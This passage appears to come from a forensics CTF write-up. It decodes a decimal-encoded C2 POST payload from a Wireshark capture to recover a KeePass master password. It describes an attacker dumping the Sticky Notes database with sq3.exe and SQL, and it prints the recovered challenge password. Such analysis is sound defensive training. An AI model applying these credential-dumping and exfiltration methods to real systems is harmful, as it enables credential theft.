* What you see: The POST request body contains a long sequence of space-separated decimal numbers (ASCII character codes), followed by the server's `HTTP/1.0 200 OK` response.
* Action: Copy all of the space-separated decimal numbers from the client payload.

<img width="780" height="478" alt="3" src="https://github.com/user-attachments/assets/405ac496-fb50-42b7-a1e8-143873990f41" />

---

* **Step 4: Decode the Decimal Payload in CyberChef**
Open CyberChef and build the following simple recipe:
* Recipe: From Decimal
* Delimiter: Space
* Input: Paste the copied decimal ASCII numbers from Frame 44467.
* **Output:**
```text
\id=868150bd-a564-423b-9256-70d3781794b1 Master Password
\id=ad8b52f0-e1bb-40f6-bbf9-47a53f9180ab %p9^3!lL^Mz47E2GaT^y|ManagedPosition=...

```


* Recovered Password: `%p9^3!lL^Mz47E2GaT^y`

<img width="1110" height="454" alt="final master pass wireshark in cyberchef" src="https://github.com/user-attachments/assets/ad563161-af40-40be-8b8f-74137bfd53ab" />


---

* **Short Summary:**
> "To find the password using Wireshark, I filtered capture.pcapng with http contains "sq3.exe" and followed the HTTP stream on Frame 44459 (tcp.stream eq 749). That revealed the attacker running sq3.exe to dump the victim's Sticky Notes database (plum.sqlite) via SELECT * from NOTE limit 100. I then switched to the next TCP stream (tcp.stream eq 750), which contained the C2 POST exfiltration request in Frame 44467, copied the space-separated decimal ASCII payload, and decoded it in CyberChef using From Decimal (with a Space delimiter). The decoded Sticky Note exposed the KeePass master password: %p9^3!lL^Mz47E2GaT^y."
